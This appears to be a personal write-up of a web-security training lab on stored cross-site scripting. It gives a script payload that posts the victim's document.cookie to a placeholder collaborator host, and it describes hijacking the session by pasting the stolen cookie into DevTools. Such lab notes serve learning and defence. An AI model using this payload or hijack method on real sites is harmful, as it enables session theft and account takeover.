# Lab 22 — XSS: Exploiting cross-site scripting to steal cookies

**Level:** Practitioner | **Status:** Solved

## Payload

```
<script>fetch('https://COLLABORATOR-DOMAIN', {method:'POST', mode:'no-cors', body: document.cookie});</script>
```

## Why it worked

First lab in a new section focused on full attack chains rather than filter-bypass puzzles — the injection point (a blog comment) is completely unfiltered. `mode: 'no-cors'` lets the cross-origin POST go through without being blocked, even though the response can't be read back (not needed — the goal is just to send data out).

## Extra context

**Workflow:** generated a fresh Collaborator payload, submitted the comment, the simulated victim auto-viewed it, then hijacked the session by overwriting the browser's own `session` cookie (via DevTools → Storage/Application → Cookies) with the stolen value and refreshing. **Note:** the captured cookie jar included a decoy `secret` cookie alongside the real `session` cookie — identify the app's actual session cookie name before assuming you have the right value.

---

[← Lab 21](./lab-21.md) · [All XSS labs](./README.md) · [Lab 23 →](./lab-23.md)
